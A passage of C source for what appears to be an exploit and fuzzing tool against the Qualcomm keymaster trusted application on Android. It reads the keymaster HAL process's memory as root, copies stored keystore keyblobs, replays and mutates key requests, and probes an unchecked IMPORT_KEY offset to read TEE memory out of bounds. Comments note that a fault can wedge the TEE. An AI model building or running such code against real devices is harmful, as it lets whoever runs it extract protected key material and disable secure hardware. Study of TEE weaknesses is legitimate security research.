                if (!(r0 || r1 || r2 || r3)) continue;
                hits++;
                if (out) {
                    fprintf(out, "FPHIT region=%lx off=%lx w=%08x %08x r=%08x %08x %08x %08x\n",
                            a, off + (unsigned long)i2, w0, w1, r0, r1, r2, r3);
                    for (int k = 0; k < 192; k += 16) {
                        fprintf(out, "%04x:", k);
                        for (int j = 0; j < 16; j++) fprintf(out, " %02x", buf[i2 + k + j]);
                        fprintf(out, "\n");
                    }
                    fflush(out); fsync(fileno(out));
                }
            }
            off += n;
        }
    }
    free(buf);
    close(mfd);
    fclose(mf);
    if (out) fclose(out);
}

/* Scan the keymaster HAL's memory for live BEGIN (0x10f) and GENERATE (0x108)
 * request buffers and hexdump them to kmreq.log. Ground truth for blob+params. */
static void scan_hal_requests(void)
{
    int pid = find_keymaster_pid();
    if (pid <= 0) return;
    char mpath[64], mempath[64];
    snprintf(mpath, sizeof(mpath), "/proc/%d/maps", pid);
    snprintf(mempath, sizeof(mempath), "/proc/%d/mem", pid);
    int hits = 0;
    FILE *out = fopen("/data/local/tmp/kmreq.log", "a");
    if (out) { fprintf(out, "SCAN pid=%d\n", pid); fflush(out); fsync(fileno(out)); }
    FILE *mf = fopen(mpath, "r");
    if (!mf) { if (out) fprintf(out, "NOMAPS errno=%d\n", errno); goto done; }
    int mfd = open(mempath, O_RDONLY);
    if (mfd < 0) {
        if (out) { fprintf(out, "NO_MEM errno=%d\n", errno); fflush(out); fsync(fileno(out)); }
        fclose(mf);
        goto done;
    }
    uint8_t *buf = malloc(0x100000);
    if (!buf) { close(mfd); fclose(mf); goto done; }
    char line[256];
    while (fgets(line, sizeof(line), mf) && hits < 6) {
        unsigned long a = 0, b = 0;
        char perms[8] = {0};
        if (sscanf(line, "%lx-%lx %7s", &a, &b, perms) != 3) continue;
        if (perms[0] != 'r') continue;
        if (b <= a || (b - a) > 0x8000000UL) continue;
        for (unsigned long off = a; off < b && hits < 6; ) {
            size_t want = (b - off > 0x100000) ? 0x100000 : (size_t)(b - off);
            ssize_t n = pread(mfd, buf, want, (off_t)off);
            if (n <= 0) break;
            for (ssize_t i = 0; i + 0x18 <= n; i++) {
                uint32_t w0, w1, w2, w3, w4, w5;
                memcpy(&w0, buf + i, 4); memcpy(&w1, buf + i + 4, 4);
                memcpy(&w2, buf + i + 8, 4); memcpy(&w3, buf + i + 12, 4);
                memcpy(&w4, buf + i + 16, 4); memcpy(&w5, buf + i + 20, 4);
                int is_begin = (w0 == 0x10f && w1 <= 3 && w2 == 0x18 &&
                                w3 >= 0x100 && w3 <= 0x800 &&
                                w4 == 0x18 + w3 && w5 <= 64);
                int is_gen = (w0 == 0x108 && w1 == 0x0c && w2 <= 64);
                if (!is_begin && !is_gen) continue;
                hits++;
                if (is_begin && !g_req_len) {
                    uint32_t poff = w4, cnt = w5, vbytes = 0;
                    for (uint32_t e = 0; e < cnt && e < 32; e++) {
                        uint32_t elen;
                        memcpy(&elen, buf + i + poff + e * 12 + 8, 4);
                        if (elen < 0x1000) vbytes += elen;
                    }
                    uint32_t rl = poff + cnt * 12 + vbytes;
                    if (rl >= 0x18 && rl <= sizeof(g_req) && i + (ssize_t)rl <= n) {
                        memcpy(g_req, buf + i, rl);
                        g_req_len = rl;
                    }
                }
                if (out) {
                    fprintf(out, "HIT %s pid=%d region=%lx off=%lx w=%08x %08x %08x %08x %08x %08x\n",
                            is_begin ? "BEGIN" : "GEN", pid, a, off + (unsigned long)i,
                            w0, w1, w2, w3, w4, w5);
                    size_t dump = is_begin ? (size_t)(0x18 + w3 + 0x100) : 0x200;
                    if (dump > 0x900) dump = 0x900;
                    for (size_t k = 0; k < dump && i + (ssize_t)k < n; k += 16) {
                        fprintf(out, "%04zx:", k);
                        for (size_t j = 0; j < 16 && i + (ssize_t)(k + j) < n; j++)
                            fprintf(out, " %02x", buf[i + k + j]);
                        fprintf(out, "\n");
                    }
                    fflush(out); fsync(fileno(out));
                }
                break;
            }
            off += n;
        }
    }
    free(buf);
    close(mfd);
    fclose(mf);
done:
    if (out) {
        fprintf(out, "SCAN_DONE hits=%d errno=%d\n", hits, errno);
        fflush(out); fsync(fileno(out));
        fclose(out);
    }
}

/* Capture the real framework keyblob from the keystore file (root only):
 * keep the whole soft blob so slices at several offsets can be tested, and
 * remember the offset whose inner header sits at +0x20. */
static void capture_appblob(void)
{
    static const uint8_t pat[16] = {
        0x20, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x02, 0x00, 0x00, 0x00, 0x40, 0x00, 0x00, 0x00
    };
    DIR *d = opendir("/data/misc/keystore/user_0");
    if (!d) return;
    struct dirent *de;
    while ((de = readdir(d))) {
        if (!strstr(de->d_name, "kmtest")) continue;
        char path[256];
        snprintf(path, sizeof(path), "/data/misc/keystore/user_0/%s", de->d_name);
        int fd = open(path, O_RDONLY);
        if (fd < 0) continue;
        ssize_t n = read(fd, g_appfile, sizeof(g_appfile));
        close(fd);
        if (n < 0x350) continue;
        g_appfile_len = (uint32_t)n;
        for (ssize_t i = 0x20; i + 0x330 <= n; i++) {
            if (memcmp(g_appfile + i, pat, sizeof(pat)) == 0) {
                ssize_t b = i - 0x20;
                if (b >= 0 && b + 0x350 <= n) {
                    memcpy(g_appblob, g_appfile + b, 0x350);
                    g_appblob_len = 0x350;
                    fprintf(stderr, "[*] appblob captured at file off %#zx\n", (size_t)b);
                    break;
                }
            }
        }
        break;
    }
    closedir(d);
}

static int fuzz_send(struct QSEECom_handle *h, FILE *o, int *sends, int *fails,
                     uint32_t cmd, int it, int kind, uint8_t *sb, uint32_t len)
{
    char pre[160];
    snprintf(pre, sizeof(pre), "SEND cmd=%#06x it=%d kind=%d len=%#x\n",
             cmd, it, kind, len);
    fprintf(o, "%s", pre); fflush(o); fsync(2); net_line(pre);
    uint8_t rb[4096];
    memset(rb, 0xa5, sizeof(rb)); /* sentinel: distinguish "wrote 0" from "no write" */
    errno = 0; send_alarmed = 0; alarm(3);
    int rc = QSEECom_send_cmd(h, sb, len, rb, sizeof(rb));
    alarm(0);
    memcpy(g_fuzz_rb, rb, sizeof(g_fuzz_rb));
    uint32_t w[4] = {0};
    memcpy(w, rb, 16);
    g_fuzz_status = w[0];
    char rl[256];
    snprintf(rl, sizeof(rl), "RESP cmd=%#06x it=%d rc=%d errno=%d%s resp=%08x %08x %08x %08x\n",
             cmd, it, rc, errno, send_alarmed ? " ALARM" : "",
             w[0], w[1], w[2], w[3]);
    fprintf(o, "%s", rl); fflush(o); fsync(2); net_line(rl);
    (*sends)++;
    if (rc != 0) {
        (*fails)++;
        if (*fails >= 3) {
            if (!km_alive(h)) return -2;
            *fails = 0;
        }
    } else {
        *fails = 0;
    }
    if ((*sends % 32) == 0 && !km_alive(h)) return -2;
    return rc;
}

/* 0x10b IMPORT_KEY: the handler passes K (@+0x10) as cmd+K and M (@+0x14) as
 * a size to the shared key routine 0x10868 with NO range check against
 * cmd_len (keymaster-legacy.md 12.2). This gated probe (marker /data/local/
 * tmp/hkm_on) sends structurally valid imports whose key material starts
 * in-buffer (control) and walks K past the end of the 0x1000 shared page,
 * sweeping M upward. A fault wedges the TEE, so this runs LAST in a window.
 * NOT for unattended use without the marker. */
static void km_import_probe(struct QSEECom_handle *h, FILE *o)
{
    if (access("/data/local/tmp/hkm_on", F_OK) != 0) return;
    /* Start from the known-good template (W=3, L=0x28, N=6, K=0x18, M=0x10)
       which imports successfully; only K and M change. Each pair is sent
       with len = max(0x70, K+M) capped at 0x800, so in-page key material is
       attacker-controlled (0x5a fill); reads past 0x800/0x1000 are the OOB. */
    /* Known-key differential: key A (0x41..) at 0x18 and key B (0xa1..) at
     * 0x80, imports at K=0x18 and K=0x80, FULL response dumped. If the TA's
     * key blob carries the imported material, A/B appear in the dump and
     * import-at-K becomes a 16-byte read of cmd+K in TEE memory. Crash-free:
     * both K are in our copied 0x100-byte request. */
    static const uint32_t Ks[] = { 0x18, 0x80 };
    uint8_t sb[0x800];
    int sends = 0, fails = 0, it = 7000;
    char ln[256];
    for (size_t t = 0; t < 2; t++) {
        memset(sb, 0, sizeof(sb));
        fuzz_build(0x10b, sb); /* W=3, six params, 0x70 */
        for (int i = 0; i < 16; i++) {
            sb[0x18 + i] = (uint8_t)(0x41 + i); /* key A */
            sb[0x80 + i] = (uint8_t)(0xa1 + i); /* key B */
        }
        put32(sb, 0x10, Ks[t]);
        put32(sb, 0x14, 0x10);
        snprintf(ln, sizeof(ln), "== kmd K=%#x M=0x10 len=0x100\n", Ks[t]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (fuzz_send(h, o, &sends, &fails, 0x10b, it++, 810 + (int)t,
                      sb, 0x100) == -2) {
            snprintf(ln, sizeof(ln), "== kmd aborted after %d sends\n", sends);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            return;
        }
        for (uint32_t off = 0; off < 0x400; off += 16) {
            int p = snprintf(ln, sizeof(ln), "== kmr %03x:", off);
            for (int j = 0; j < 16; j++)
                p += snprintf(ln + p, sizeof(ln) - p, " %02x",
                              g_fuzz_rb[off + j]);
            snprintf(ln + p, sizeof(ln) - p, "\n");
            fprintf(o, "%s", ln); net_line(ln);
        }
        fflush(o); fsync(2);
    }
}

/* BEGIN -> UPDATE/FINISH/ABORT using the handle the TA returns in rsp+0x10. */
static void chain_probe(struct QSEECom_handle *h, FILE *o, int *sends,
                        int *fails, int *aborted)
{
    uint8_t sb[0x200];
    uint64_t hd = 0;
    /* BEGIN: all four header words at +8,+0xc,+0x10,+0x14 must be nonzero */
    memset(sb, 0, sizeof(sb));
    put32(sb, 0, 0x10f);
    put32(sb, 4, 0);
    put32(sb, 8, 1); put32(sb, 0xc, 1); put32(sb, 0x10, 1); put32(sb, 0x14, 1);
    if (fuzz_send(h, o, sends, fails, 0x10f, 5000, 500, sb, 0x18) == -2) {
        *aborted = 1;
        return;
    }
    memcpy(&hd, g_fuzz_rb + 0x10, 8);
    fprintf(o, "== chain handle=%016llx status=%#x\n",
            (unsigned long long)hd, g_fuzz_status);
    fflush(o); fsync(2);
    if (g_fuzz_status != 0 || hd == 0) return;
    for (int dl = 0; dl < 3 && !*aborted; dl++) {
        uint32_t data_len = (dl == 0) ? 0 : (dl == 1) ? 0x10 : 0x40;
        memset(sb, 0, sizeof(sb));
        put32(sb, 0, 0x111);
        memcpy(sb + 4, &hd, 8);
        put32(sb, 0xc, 0x20); put32(sb, 0x10, 0x10);
        put32(sb, 0x14, 0); put32(sb, 0x18, 0);
        for (uint32_t i = 0; i < data_len && 0x1c + i < sizeof(sb); i++)
            sb[0x1c + i] = (uint8_t)(0x42 + (i & 0xf));
        if (fuzz_send(h, o, sends, fails, 0x111, 5100 + dl, 510 + dl,
                      sb, 0x1c + data_len) == -2) { *aborted = 1; break; }
    }
    if (!*aborted) {
        memset(sb, 0, sizeof(sb));
        put32(sb, 0, 0x112);
        memcpy(sb + 4, &hd, 8);
        put32(sb, 0xc, 0x20); put32(sb, 0x10, 0x10);
        put32(sb, 0x14, 0); put32(sb, 0x18, 0);
        if (fuzz_send(h, o, sends, fails, 0x112, 5200, 520, sb, 0x1c) == -2)
            *aborted = 1;
    }
    if (!*aborted) {
        memset(sb, 0, sizeof(sb));
        put32(sb, 0, 0x113);
        memcpy(sb + 4, &hd, 8);
        if (fuzz_send(h, o, sends, fails, 0x113, 5300, 530, sb, 0xc) == -2)
            *aborted = 1;
    }
}

/* --- key-material builders for the W=1 import path --- */
static uint8_t *der_tlv(uint8_t *p, uint8_t tag, uint32_t len, const uint8_t *val)
{
    *p++ = tag;
    if (len < 0x80) { *p++ = (uint8_t)len; }
    else if (len < 0x100) { *p++ = 0x81; *p++ = (uint8_t)len; }
    else if (len < 0x10000) { *p++ = 0x82; *p++ = (uint8_t)(len >> 8); *p++ = (uint8_t)len; }
    else { *p++ = 0x83; *p++ = (uint8_t)(len >> 16); *p++ = (uint8_t)(len >> 8); *p++ = (uint8_t)len; }
    if (val) memcpy(p, val, len);
    return p + len;
}

/* RSA W=1: PKCS#8 PrivateKeyInfo wrapping a PKCS#1 RSAPrivateKey.
 * v=0 bare PKCS#1, v=1 PKCS#8.  modbytes = KEY_SIZE/8. */
static uint32_t build_rsa(uint8_t *d, int v, uint32_t modbytes)
{
    uint8_t body[0x1000], pkcs1[0x1000];
    uint8_t n[0x200], e[3] = {0x01, 0x00, 0x01}, dd[0x200];
    uint8_t p1[0x100], p2[0x100], dp[0x100], dq[0x100], qinv[0x100];
    uint32_t half = modbytes / 2;
    if (modbytes > sizeof(n)) return 0;
    memset(n, 0x41, modbytes); memset(dd, 0x42, modbytes);
    memset(p1, 0x43, half); memset(p2, 0x44, half);
    memset(dp, 0x45, half); memset(dq, 0x46, half); memset(qinv, 0x47, half);
    uint8_t *p = body;
    p = der_tlv(p, 0x02, 1, (const uint8_t *)"\x00");
    p = der_tlv(p, 0x02, modbytes, n);
    p = der_tlv(p, 0x02, 3, e);
    p = der_tlv(p, 0x02, modbytes, dd);
    p = der_tlv(p, 0x02, half, p1);
    p = der_tlv(p, 0x02, half, p2);
    p = der_tlv(p, 0x02, half, dp);
    p = der_tlv(p, 0x02, half, dq);
    p = der_tlv(p, 0x02, half, qinv);
    uint8_t *q = der_tlv(pkcs1, 0x30, (uint32_t)(p - body), body);
    uint32_t pklen = (uint32_t)(q - pkcs1);
    if (v == 0) { memcpy(d, pkcs1, pklen); return pklen; }
    static const uint8_t rsaoid[] = {0x06,0x09,0x2a,0x86,0x48,0x86,0xf7,0x0d,0x01,0x01,0x01};
    uint8_t alg[sizeof(rsaoid) + 2];
    memcpy(alg, rsaoid, sizeof(rsaoid)); alg[sizeof(rsaoid)] = 0x05; alg[sizeof(rsaoid)+1] = 0x00;
    uint8_t *w = body;
    w = der_tlv(w, 0x02, 1, (const uint8_t *)"\x00");
    w = der_tlv(w, 0x30, sizeof(alg), alg);
    w = der_tlv(w, 0x04, pklen, pkcs1);
    uint8_t *r = der_tlv(d, 0x30, (uint32_t)(w - body), body);
    return (uint32_t)(r - d);
}

/* EC W=1: vendor struct, not DER.
 * +0 curve_id; offsets at +4/+0xc/+0x14; lengths at +8/+0x10/+0x18 (all L);
 * data at 0x1c, 3*L bytes; M = 0x1c + 3L. */
static uint32_t build_ec(uint8_t *d, uint32_t curve_id, uint32_t L)
{
    uint32_t M = 0x1c + 3 * L;
    memset(d, 0, M);
    put32(d, 0, curve_id);
    put32(d, 4, 0x1c); put32(d, 8, L);
    put32(d, 0xc, 0x1c + L); put32(d, 0x10, L);
    put32(d, 0x14, 0x1c + 2 * L); put32(d, 0x18, L);
    for (uint32_t i = 0; i < 3 * L; i++) d[0x1c + i] = (uint8_t)(0x50 + (i & 0xf));
    return M;
}

/* BEGIN: GENERATE, then probe keyblob variants x params sets for a handle. */
static void chain2_probe(struct QSEECom_handle *h, FILE *o, int *sends,
                         int *fails, int *aborted)
{
    uint8_t sb[0x1200];
    uint8_t gb[0x54];
    uint8_t rbgen[4096];
    /* Replicate HwKmOpen: 4-byte GET_VERSION (0x200) triggers the TA's 0x77c
       storage/init gate before any operation command. */
    {
        uint8_t ib[4] = {0x00, 0x02, 0x00, 0x00};
        char iline[160];
        if (fuzz_send(h, o, sends, fails, 0x200, 6300, 630, ib, 4) != -2) {
            snprintf(iline, sizeof(iline), "== chain2 init200 status=%#x resp=%08x %08x %08x\n",
                     g_fuzz_status, ((uint32_t *)g_fuzz_rb)[1],
                     ((uint32_t *)g_fuzz_rb)[2], ((uint32_t *)g_fuzz_rb)[3]);
            fprintf(o, "%s", iline); net_line(iline); fflush(o); fsync(2);
        }
    }
    if (g_req_len >= 0x18 && g_req_len <= sizeof(g_req)) {
        char rline[160];
        uint64_t rh = 0;
        if (fuzz_send(h, o, sends, fails, 0x10f, 6400, 640, g_req, g_req_len) != -2) {
            memcpy(&rh, g_fuzz_rb + 0x10, 8);
            snprintf(rline, sizeof(rline), "== chain2 replay len=%#x status=%#x handle=%016llx\n",
                     g_req_len, g_fuzz_status, (unsigned long long)rh);
            fprintf(o, "%s", rline); net_line(rline); fflush(o); fsync(2);
        }
    }
    memset(gb, 0, sizeof(gb));
    put32(gb, 0, 0x108); put32(gb, 4, 0x0c); put32(gb, 8, 6);
    {
        uint32_t p = 0x0c;
        put32(gb, p, 0x20000001); put32(gb, p + 4, 0); put32(gb, p + 8, 0); p += 12;
        put32(gb, p, 0x20000001); put32(gb, p + 4, 1); put32(gb, p + 8, 0); p += 12;
        put32(gb, p, 0x10000002); put32(gb, p + 4, 0x20); put32(gb, p + 8, 0); p += 12;
        put32(gb, p, 0x30000003); put32(gb, p + 4, 0x80); put32(gb, p + 8, 0); p += 12;
        put32(gb, p, 0x20000004); put32(gb, p + 4, 2); put32(gb, p + 8, 0); p += 12;
        put32(gb, p, 0x20000006); put32(gb, p + 4, 0x40); put32(gb, p + 8, 0); p += 12;
    }
    if (fuzz_send(h, o, sends, fails, 0x108, 6000, 600, gb, 0x54) == -2) {
        *aborted = 1; return;
    }
    uint32_t tot = 0;
    char ln[256];
    memcpy(rbgen, g_fuzz_rb, sizeof(rbgen)); /* BEGIN responses overwrite g_fuzz_rb */
    memcpy(&tot, rbgen + 4, 4);
    snprintf(ln, sizeof(ln), "== chain2 gen status=%#x total=%#x\n", g_fuzz_status, tot);
    fprintf(o, "%s", ln); net_line(ln);
    for (int r = 0; r < 0x400; r += 16) {
        int p = snprintf(ln, sizeof(ln), "== rsp %02x:", r);
        for (int i = 0; i < 16 && p < (int)sizeof(ln) - 4; i++)
            p += snprintf(ln + p, sizeof(ln) - p, " %02x", rbgen[r + i]);
        snprintf(ln + p, sizeof(ln) - p, "\n");
        fprintf(o, "%s", ln); net_line(ln);
    }
    fflush(o); fsync(2);
    if (g_fuzz_status != 0 || tot < 0x20 || tot > 0x1000) return;
    uint64_t live = 0;
    int vn = 0;
    /* pass 7: the composite HAL blob = response[0x20..0x3e8): authenticated
       part 0x350 + params table 0x6c (9 entries) + third component 0xc,
       i.e. exactly the descriptor {0x350, 0x6c, 0xc, total 0x3c8}. The
       params pointer points INSIDE the copied blob at blob+0x350 and the
       count is the blob's own 9-entry table, not a caller param set. */
    {
        static const struct { uint32_t p10, n, w4; } comp[] = {
            {0x368, 9, 0}, {0x368, 9, 0x80}, {0x6c, 9, 0},
            {0x368, 8, 0}, {0x368, 0x6c, 0}, {0x0, 9, 0},
            {0x368, 6, 0}, {0x368, 7, 0}, {0x368, 2, 0},
        };
        uint32_t koff = 0x18, alen = 0x350, total = 0x3c8;
        for (size_t hi = 0; hi < sizeof(comp) / sizeof(comp[0]) && !*aborted && !live; hi++) {
            if (koff + total > sizeof(rbgen) || koff + total > sizeof(sb)) continue;
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, 0x10f);
            put32(sb, 4, comp[hi].w4);
            put32(sb, 8, koff); put32(sb, 0xc, alen);
            put32(sb, 0x10, comp[hi].p10); put32(sb, 0x14, comp[hi].n);
            memcpy(sb + koff, rbgen + 0x20, total);
            if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                          sb, koff + total) == -2) { *aborted = 1; break; }
            memcpy(&live, g_fuzz_rb + 0x10, 8);
            snprintf(ln, sizeof(ln), "== chain2 begin comp p10=%#x n=%#x w4=%#x status=%#x handle=%016llx\n",
                     comp[hi].p10, comp[hi].n, comp[hi].w4, g_fuzz_status,
                     (unsigned long long)live);
            fprintf(o, "%s", ln); net_line(ln);
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    static const struct { uint32_t off, size; } ksrc[] = {
        {0x00, 0x3e8}, {0x00, 0x3e4}, {0x04, 0x3e4}, {0x04, 0x3e8},
        {0x00, 0x3c8}, {0x00, 0x3d0}, {0x04, 0x3c8}, {0x04, 0x3cc},
        {0x08, 0x3c8}, {0x08, 0x3a8}, {0x08, 0x370},
        {0x10, 0x360}, {0x20, 0x330}, {0x20, 0x340}, {0x20, 0x350},
        {0x20, 0x360}, {0x20, 0x370}, {0x20, 0x390}, {0x20, 0x3a8},
        {0x20, 0x3c8}, {0x24, 0x350}, {0x24, 0x3a8}, {0x28, 0x350},
        {0x28, 0x3a8}, {0x30, 0x340}, {0x3c, 0x334}, {0x40, 0x330},
        {0x40, 0x350}, {0x40, 0x370}, {0x40, 0x390}, {0x40, 0x3c8},
        {0x40, 0x3d0},
    };
    static const struct { uint32_t off, size; } w4src[] = {
        {0x04, 0x3c8}, {0x08, 0x3c8}, {0x20, 0x350}, {0x40, 0x370},
    };
    /* param sets: 0 ALG/MODE/PAD; 1 PURPOSE+ALG/MODE/PAD;
       2 ALG/KEY_SIZE/MODE/PAD; 3 PURPOSE+ALG/KEY_SIZE/MODE/PAD */
    static const uint32_t ptag[5][6] = {
        {0x10000002, 0x20000004, 0x20000006, 0, 0, 0},
        {0x20000001, 0x10000002, 0x20000004, 0x20000006, 0, 0},
        {0x10000002, 0x30000003, 0x20000004, 0x20000006, 0, 0},
        {0x20000001, 0x10000002, 0x30000003, 0x20000004, 0x20000006, 0},
        {0x20000001, 0x20000001, 0x10000002, 0x30000003, 0x20000004, 0x20000006},
    };
    static const uint32_t pval[5][6] = {
        {0x20, 2, 0x40, 0, 0, 0},
        {0, 0x20, 2, 0x40, 0, 0},
        {0x20, 0x80, 2, 0x40, 0, 0},
        {0, 0x20, 0x80, 2, 0x40, 0},
        {0, 1, 0x20, 0x80, 2, 0x40},
    };
    static const uint32_t pnum[5] = {3, 4, 4, 5, 6};
    /* pass 8: AES-CBC operation NONCE/IV param on the authenticating blob.
       Tag 0x900003e9; entry {tag, off, 16} with off RELATIVE to the params
       base (cmd+poff), bytes after the table (off >= N*12). */
    {
        static const uint32_t ntags[] = {0x900003e9, 0x900002c1};
        for (size_t ti = 0; ti < sizeof(ntags) / sizeof(ntags[0]) && !*aborted && !live; ti++) {
            for (int bps = 0; bps < 2 && !*aborted && !live; bps++) {
                int pss = bps ? 4 : 3;
                uint32_t kb = pnum[pss];
                uint32_t N = kb + 1;
                uint32_t koff = 0x18, ksize = 0x350;
                uint32_t poff = (koff + ksize + 3) & ~3u;
                uint32_t voff = 12 * N;
                uint32_t iv_at = poff + voff;
                if (iv_at + 16 > sizeof(sb)) continue;
                memset(sb, 0, sizeof(sb));
                put32(sb, 0, 0x10f);
                put32(sb, 4, 0);
                put32(sb, 8, koff); put32(sb, 0xc, ksize);
                put32(sb, 0x10, poff); put32(sb, 0x14, N);
                memcpy(sb + koff, rbgen + 0x20, ksize);
                {
                    uint32_t q = poff;
                    for (uint32_t pi = 0; pi < kb; pi++, q += 12) {
                        put32(sb, q, ptag[pss][pi]); put32(sb, q + 4, pval[pss][pi]);
                        put32(sb, q + 8, 0);
                    }
                    put32(sb, q, ntags[ti]); put32(sb, q + 4, voff); put32(sb, q + 8, 16);
                }
                for (int i = 0; i < 16; i++) sb[iv_at + i] = (uint8_t)(0x10 + i);
                if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                              sb, iv_at + 16) == -2) { *aborted = 1; break; }
                memcpy(&live, g_fuzz_rb + 0x10, 8);
                snprintf(ln, sizeof(ln), "== chain2 begin nonce tag=%#x ps%d n=%#x voff=%#x status=%#x handle=%016llx\n",
                         ntags[ti], pss, N, voff, g_fuzz_status, (unsigned long long)live);
                fprintf(o, "%s", ln); net_line(ln);
                fflush(o); fsync(2);
                if (g_fuzz_status != 0) live = 0;
                vn++;
            }
        }
    }
    /* pass 11: regenerate with ALGORITHM first in the param table, then
       BEGIN with that blob (tests positional alg parsing in ctx setup). */
    {
        uint8_t gb2[0x54];
        uint8_t rb2[4096];
        uint32_t p = 0x0c;
        memset(gb2, 0, sizeof(gb2));
        put32(gb2, 0, 0x108); put32(gb2, 4, 0x0c); put32(gb2, 8, 6);
        put32(gb2, p, 0x10000002); put32(gb2, p + 4, 0x20); put32(gb2, p + 8, 0); p += 12;
        put32(gb2, p, 0x30000003); put32(gb2, p + 4, 0x80); put32(gb2, p + 8, 0); p += 12;
        put32(gb2, p, 0x20000004); put32(gb2, p + 4, 2); put32(gb2, p + 8, 0); p += 12;
        put32(gb2, p, 0x20000006); put32(gb2, p + 4, 0x40); put32(gb2, p + 8, 0); p += 12;
        put32(gb2, p, 0x20000001); put32(gb2, p + 4, 0); put32(gb2, p + 8, 0); p += 12;
        put32(gb2, p, 0x20000001); put32(gb2, p + 4, 1); put32(gb2, p + 8, 0); p += 12;
        if (fuzz_send(h, o, sends, fails, 0x108, 6500, 650, gb2, p) != -2
            && g_fuzz_status == 0) {
            memcpy(rb2, g_fuzz_rb, sizeof(rb2));
            snprintf(ln, sizeof(ln), "== chain2 gen2 status=0 total=%#x off=%#x len=%#x\n",
                     rb2[4], rb2[8], rb2[0xc]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            for (int v = 0; v < 3 && !*aborted && !live; v++) {
                uint32_t koff = 0x18, ksize = 0x350;
                uint32_t poff = (koff + ksize + 3) & ~3u;
                uint32_t ps = (v == 2) ? 4 : 3;
                uint32_t N = pnum[ps];
                memset(sb, 0, sizeof(sb));
                put32(sb, 0, 0x10f);
                put32(sb, 4, 0);
                put32(sb, 8, koff); put32(sb, 0xc, ksize);
                put32(sb, 0x10, poff); put32(sb, 0x14, N);
                memcpy(sb + koff, rb2 + 0x20, ksize);
                {
                    uint32_t q = poff;
                    for (uint32_t pi = 0; pi < N; pi++, q += 12) {
                        put32(sb, q, ptag[ps][pi]); put32(sb, q + 4, pval[ps][pi]);
                        put32(sb, q + 8, 0);
                    }
                }
                if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                              sb, poff + 12 * N) == -2) { *aborted = 1; break; }
                memcpy(&live, g_fuzz_rb + 0x10, 8);
                snprintf(ln, sizeof(ln), "== chain2 begin gen2 ps%d n=%#x status=%#x handle=%016llx\n",
                         ps, N, g_fuzz_status, (unsigned long long)live);
                fprintf(o, "%s", ln); net_line(ln);
                fflush(o); fsync(2);
                if (g_fuzz_status != 0) live = 0;
                vn++;
            }
        }
    }
    /* pass 19: soft-keymaster style begin: HW blob 0x350 + the blob's own
       9-entry key param table (response+0x370, 0x6c bytes) PLUS NONCE. */
    {
        for (uint32_t pur = 0; pur < 2 && !*aborted && !live; pur++) {
            uint32_t koff = 0x18, ksize = 0x350;
            uint32_t poff = (koff + ksize + 3) & ~3u;
            uint32_t N = 10, voff = 12 * N;
            uint32_t iv_at = poff + voff;
            if (poff + 0x6c > sizeof(rbgen)) continue;
            memset(sb, 0, sizeof(sb));
            put32(sb, 0, 0x10f);
            put32(sb, 4, pur);
            put32(sb, 8, koff); put32(sb, 0xc, ksize);
            put32(sb, 0x10, poff); put32(sb, 0x14, N);
            memcpy(sb + koff, rbgen + 0x20, ksize);
            memcpy(sb + poff, rbgen + 0x370, 0x6c);
            put32(sb, poff + 0x6c, 0x900003e9);
            put32(sb, poff + 0x6c + 4, voff);
            put32(sb, poff + 0x6c + 8, 16);
            for (int i = 0; i < 16; i++) sb[iv_at + i] = (uint8_t)(0x40 + i);
            if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                          sb, iv_at + 16) == -2) { *aborted = 1; break; }
            memcpy(&live, g_fuzz_rb + 0x10, 8);
            snprintf(ln, sizeof(ln), "== chain2 begin keyp pur=%#x status=%#x handle=%016llx\n",
                     pur, g_fuzz_status, (unsigned long long)live);
            fprintf(o, "%s", ln); net_line(ln);
            fflush(o); fsync(2);
            if (g_fuzz_status != 0) live = 0;
            vn++;
        }
    }
    /* pass 20: BEGIN with the real framework keyblob captured from the
       keystore file (the same 0x350 slice the HAL passes), framework params. */
    if (g_appblob_len == 0x350) {
        for (int variant = 0; variant < 2 && !*aborted && !live; variant++) {
            for (uint32_t pur = 0; pur < 4 && !*aborted && !live; pur++) {
                static const uint32_t t4[4] = {0x10000002, 0x20000004, 0x20000006, 0x900003e9};
                static const uint32_t v4[4] = {0x20, 2, 0x40, 0};
                uint32_t koff = 0x18, ksize = 0x350;
                uint32_t poff = (koff + ksize + 3) & ~3u;
                uint32_t N = variant ? 4 : 3;
                uint32_t voff = 12 * N;
                uint32_t iv_at = poff + voff;
                memset(sb, 0, sizeof(sb));
                put32(sb, 0, 0x10f);
                put32(sb, 4, pur);
                put32(sb, 8, koff); put32(sb, 0xc, ksize);
                put32(sb, 0x10, poff); put32(sb, 0x14, N);
                memcpy(sb + koff, g_appblob, ksize);
                {
                    uint32_t q = poff;
                    for (uint32_t pi = 0; pi < N; pi++, q += 12) {
                        put32(sb, q, t4[pi]);
                        put32(sb, q + 4, (variant && pi == 3) ? voff : v4[pi]);
                        put32(sb, q + 8, (variant && pi == 3) ? 16 : 0);
                    }
                }
                uint32_t slen = poff + voff;
                if (variant) {
                    for (int i = 0; i < 16; i++) sb[iv_at + i] = (uint8_t)(0x50 + i);
                    slen = iv_at + 16;
                }
                if (fuzz_send(h, o, sends, fails, 0x10f, 6100 + vn, 610 + vn,
                              sb, slen) == -2) { *aborted = 1; break; }
                memcpy(&live, g_fuzz_rb + 0x10, 8);
                snprintf(ln, sizeof(ln), "== chain2 begin appblob var%d pur=%#x status=%#x handle=%016llx\n",
                         variant, pur, g_fuzz_status, (unsigned long long)live);
                fprintf(o, "%s", ln); net_line(ln);
                fflush(o); fsync(2);
                if (g_fuzz_status != 0) live = 0;
                vn++;
            }
        }
    }
    /* pass 21: scan 4-byte-aligned slice starts in the stored soft blob; the
       TA authenticates exactly one range, so a -24 marks the true slice. */
    if (g_appfile_len >= 0x350 && g_appfile_len <= sizeof(g_appfile)) {
        uint32_t maxoff = g_appfile_len - 0x350;
        if (maxoff > 0x100) maxoff = 0x100;
